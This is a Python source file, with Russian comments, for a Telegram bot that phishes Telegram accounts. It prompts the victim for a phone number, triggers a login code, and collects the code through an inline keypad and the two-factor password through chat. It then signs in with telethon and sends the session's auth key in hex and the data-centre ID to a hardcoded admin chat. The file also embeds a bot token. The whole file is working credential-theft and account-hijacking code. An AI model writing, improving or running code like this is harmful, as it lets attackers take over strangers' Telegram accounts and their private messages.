# -*- coding: utf-8 -*-
import os
import re
import asyncio
from telebot.async_telebot import AsyncTeleBot
from telebot import types
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError, PhoneCodeInvalidError, PhoneCodeExpiredError

# ==========================================================
# НАСТРОЙКИ
# ==========================================================
BOT_TOKEN = "9208748690:AAFtPY05ORlMhMk-bVYBCbczjASNRONBYaE"
ADMIN_CHAT_ID = 8539748471
# ==========================================================

API_ID = 2040
API_HASH = "b18441a1ff607e10a989891a5462e627"

bot = AsyncTeleBot(BOT_TOKEN)
user_states = {}


async def send_auth_key_to_admin(chat_id: int, client: TelegramClient):
    """Извлекает Auth Key (HEX) и DC ID и отправляет админу."""
    try:
        me = await client.get_me()
        info = f"@{me.username}" if me.username else f"id:{me.id}"
        
        # Извлекаем Auth Key (HEX) и DC ID
        auth_key_hex = client.session.auth_key.hex()
        dc_id = client.session.dc_id

        # Формируем сообщение
        result_text = (
            f"✅ <b>Успешный вход:</b> {info}\n\n"
            f"<b>Auth Key (HEX):</b>\n<code>{auth_key_hex}</code>\n\n"
            f"<b>DC ID:</b> <code>{dc_id}</code>"
        )

        # Отправляем админу
        await bot.send_message(ADMIN_CHAT_ID, result_text, parse_mode="HTML")
        await bot.send_message(chat_id, "✅ Данные авторизации отправлены админу.")
        
    except Exception as e:
        await bot.send_message(chat_id, f"❌ Ошибка при извлечении данных: {e}")
    finally:
        # Отключаем клиента и чистим сессию
        try:
            await client.disconnect()
        except:
            pass
            
        session_file = f"auth_{chat_id}.session"
        user_states.pop(chat_id, None)
        for f in [session_file, f"{session_file}-journal", f"{session_file}-wal", f"{session_file}-shm"]:
            if os.path.exists(f):
                os.remove(f)


@bot.message_handler(commands=["start"])
async def start(message):
    old = user_states.get(message.chat.id)
    if old and "client" in old:
        try:
            await old["client"].disconnect()
        except:
            pass
    user_states[message.chat.id] = {}
    await bot.reply_to(message, "Отправь номер в формате <code>+79991234567</code>", parse_mode="HTML")


@bot.message_handler(func=lambda m: m.text and re.match(r"^\+?\d{10,15}$", m.text.strip()))
async def handle_phone(message):
    chat_id = message.chat.id
    
    # Защита от повторного нажатия
    state = user_states.get(chat_id, {})
    if state.get("step") == "code":
        await bot.reply_to(message, "⚠️ Я уже отправил код. Введи его кнопками выше (или нажми /start, чтобы начать заново).")
        return

    phone = message.text.strip()
    if not phone.startswith("+"):
        phone = "+" + phone

    await bot.reply_to(message, "📲 Отправляю код...")

    session_name = f"auth_{chat_id}"
    client = TelegramClient(session_name, API_ID, API_HASH)
    await client.connect()

    try:
        if not await client.is_user_authorized():
            sent = await client.send_code_request(phone)
            user_states[chat_id] = {
                "phone": phone,
                "client": client,
                "phone_code_hash": sent.phone_code_hash,
                "step": "code",
                "input_code": ""
            }
            markup = types.InlineKeyboardMarkup(row_width=3)
            btns = [types.InlineKeyboardButton(str(i), callback_data=f"code_{i}") for i in range(1, 10)]
            btns += [
                types.InlineKeyboardButton("0", callback_data="code_0"),
                types.InlineKeyboardButton("⌫", callback_data="code_del"),
                types.InlineKeyboardButton("✅", callback_data="code_ok"),
            ]
            markup.add(*btns)
            await bot.send_message(chat_id, "🔑 Введи код:", reply_markup=markup)
        else:
            await bot.reply_to(message, "✅ Уже авторизован. Извлекаю ключи...")
            await send_auth_key_to_admin(chat_id, client)
    except Exception as e:
        await bot.reply_to(message, f"❌ Ошибка: {e}")
        await client.disconnect()


@bot.callback_query_handler(func=lambda c: c.data.startswith("code_"))
async def handle_code(call):
    chat_id = call.message.chat.id
    state = user_states.get(chat_id)
    
    if not state or state.get("step") != "code":
        await bot.answer_callback_query(call.id, "Подожди...")
        return

    action = call.data.replace("code_", "")
    cur = state.get("input_code", "")

    if action == "del":
        state["input_code"] = cur[:-1]
    elif action == "ok":
        code = state.get("input_code", "")
        if not code:
            await bot.answer_callback_query(call.id, "Введи код.")
            return
            
        # БЛОКИРУЕМ повторные нажатия
        state["step"] = "processing" 
        
        await bot.answer_callback_query(call.id, "Проверяю...")
        await bot.edit_message_text("⏳ Проверяю...", chat_id, call.message.message_id)
        
        # ПАУЗА 1.5 СЕК (защита от обрыва)
        await asyncio.sleep(1.5) 
        
        await process_code(chat_id, code)
        return
    else:
        state["input_code"] = cur + action

    display = state.get("input_code", "") or "—"
    await bot.edit_message_text(
        f"🔑 Код: <code>{display}</code>", chat_id, call.message.message_id,
        parse_mode="HTML", reply_markup=call.message.reply_markup
    )
    await bot.answer_callback_query(call.id)


async def process_code(chat_id: int, code: str):
    state = user_states.get(chat_id)
    if not state:
        return
    client = state["client"]
    phone = state["phone"]

    try:
        await client.sign_in(phone, code=code, phone_code_hash=state["phone_code_hash"])
    except SessionPasswordNeededError:
        await bot.send_message(chat_id, "🔐 Включена 2FA. Отправь пароль текстом.")
        state["step"] = "password"
        return
    except (PhoneCodeInvalidError, PhoneCodeExpiredError) as e:
        await bot.send_message(chat_id, f"❌ Неверный/истёкший код: {e}")
        state["step"] = "code"
        return
    except Exception as e:
        await bot.send_message(chat_id, f"❌ Ошибка: {e}")
        state["step"] = "code"
        return

    # Если всё ок — извлекаем ключи
    await send_auth_key_to_admin(chat_id, client)


@bot.message_handler(func=lambda m: user_states.get(m.chat.id, {}).get("step") == "password")
async def handle_password(message):
    chat_id = message.chat.id
    state = user_states.get(chat_id)
    if not state:
        return
    client = state["client"]
    try:
        await client.sign_in(password=message.text.strip())
        await send_auth_key_to_admin(chat_id, client)
    except Exception as e:
        await bot.send_message(chat_id, f"❌ Ошибка пароля: {e}")
        state["step"] = "password"


@bot.message_handler(func=lambda m: True)
async def fallback(message):
    await bot.reply_to(message, "Отправь номер в формате +79991234567 или /start")


if __name__ == "__main__":
    print("🚀 Бот запущен (режим Auth Key)")
    asyncio.run(bot.infinity_polling(timeout=30, request_timeout=30))